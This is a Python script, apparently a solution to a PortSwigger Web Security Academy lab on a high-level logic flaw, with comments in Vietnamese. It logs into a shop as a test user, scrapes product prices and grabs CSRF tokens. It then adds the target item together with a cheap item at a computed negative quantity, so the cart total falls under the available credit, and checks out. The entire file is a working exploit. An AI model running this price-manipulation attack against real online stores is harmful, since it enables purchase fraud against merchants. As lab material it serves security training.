# python business_logic_solution_3.py -t https://0aa900b703ea767d808da86200eb0099.web-security-academy.net/ -u wiener -p peter --proxy http://127.0.0.1:8080

import httpx
import re
import argparse
import time


class BusinessLogicExploit:
    def __init__(self, target_url, username, password, proxy=None):
        self.url = target_url.rstrip('/')
        self.username = username
        self.password = password

        self.domain = self.url.replace('https://', '').replace('http://', '').split('/')[0]
        self.original_session = None
        
        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=False
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")

    def extract_csrf_token(self, html_text):
        """This function extract csrf token"""
        match = re.findall(r"(?<=name=\"csrf\"\svalue=\")[^\"]+", html_text)
        if match:
            return match[0]
        return None 

    def login(self, username, password, follow_redirects=False):
        login_url = f"{self.url}/login"
        
        res = self.session.get(login_url)
        csrf_token = self.extract_csrf_token(res.text)
        
        data = {
            "username": username,
            "password": password,
            "csrf": csrf_token
        }
        
        res = self.session.post(login_url, data=data, follow_redirects=follow_redirects)
        print(f"[*] POST /login → {res.status_code}")
        return res

    def add_to_cart(self, data, follow_redirects=False):
        add_to_cart_url = f"{self.url}/cart"
        
        res = self.session.post(add_to_cart_url, data=data, follow_redirects=follow_redirects)
        print(f"[*] POST /cart → {res.status_code}")
        
        return res

    def get_cart(self, follow_redirects=False):
        get_cart_url = f"{self.url}/cart"
        
        res = self.session.get(get_cart_url, follow_redirects=follow_redirects)
        print(f"[*] GET /cart → {res.status_code}")
        
        return res
    
    def get_items(self, follow_redirects=False):
        get_items_url = f"{self.url}/"
        
        res = self.session.get(get_items_url, follow_redirects=follow_redirects)
        print(f"[*] GET / → {res.status_code}")
        
        return res
    

    def check_out(self, follow_redirects=False):
        res_get_cart = self.get_cart()

        match = re.findall(r"(?<=name\=\"csrf\"\svalue=\").*(?=\")", res_get_cart.text)
        if not match[-1]:
            print(f"[-] Get csrf_token failed")
            return
        csrf_token = match[-1]

        check_out_url = f"{self.url}/cart/checkout"

        data = {
            "csrf": csrf_token
        }
        
        res = self.session.post(check_out_url, data=data, follow_redirects=follow_redirects)
        print(f"[*] POST /cart/checkout → {res.status_code}")
        
        return res


def main():
    parser = argparse.ArgumentParser(description="Lab: High-level logic vulnerability")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-u", "--username", required=True, help="Valid username (wiener)")
    parser.add_argument("-p", "--password", required=True, help="Valid password (peter)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = BusinessLogicExploit(
        args.target,
        args.username,
        args.password,
        args.proxy
    )
    
    print(f"\n[*] STEP 1: Login {exploit_bot.username}:{exploit_bot.password}")
    res = exploit_bot.login(
        username=exploit_bot.username,
        password=exploit_bot.password,
        follow_redirects=False
    )
    
    if res.status_code != 302:
        print(f"[-] Login failed: {res.status_code}")
        return
    
    res_get_items = exploit_bot.get_items(follow_redirects=True)
    matches = re.findall(r'(?<=\$)(\d+\.\d{2})\s*\n\s*<a class="button" href="/product\?productId=(\d+)">View details</a>', res_get_items.text, re.DOTALL)      
    products = {}
    for price, pid in matches:
        products[int(pid)] = float(price)

    # In gọn
    for pid in sorted(products):
        print(f"id={pid:<3} ${products[pid]}")

    # Sau khi đã có dict `products` (id -> giá)
    # 1. Thêm áo khoác (id=1) với số lượng 1
    exploit_bot.add_to_cart(data={"productId": 1, "redir": "CART", "quantity": 1})

    # 2. Tìm sản phẩm rẻ nhất (hoặc bất kỳ sản phẩm nào có giá phù hợp)
    #    Loại trừ id=1 vì đó là mục tiêu
    cheapest_id = min((pid for pid in products if pid != 1), key=lambda x: products[x])
    cheapest_price = products[cheapest_id]

    # 3. Tính số lượng âm cần thiết
    #    Cần: 1337 + (cheapest_price * q) <= 100  →  q <= (100 - 1337) / cheapest_price
    #    Vì q âm, dùng math.floor để đảm bảo tổng <= 100
    import math
    required_qty = math.floor((100 - products[1]) / cheapest_price)

    # required_qty sẽ là số âm (ví dụ -22)
    print(f"[*] Dùng productId={cheapest_id} (${cheapest_price}) với quantity={required_qty}")

    # 4. Thêm sản phẩm trừ tiền
    exploit_bot.add_to_cart(data={
        "productId": cheapest_id,
        "redir": "CART",
        "quantity": required_qty
    })

    # 5. Checkout
    res_check_out = exploit_bot.check_out(follow_redirects=True)
    if "Congratulations, you solved the lab!" in res_check_out.text:
        print(f"[*] Solved lab!")


if __name__ == "__main__":
    main()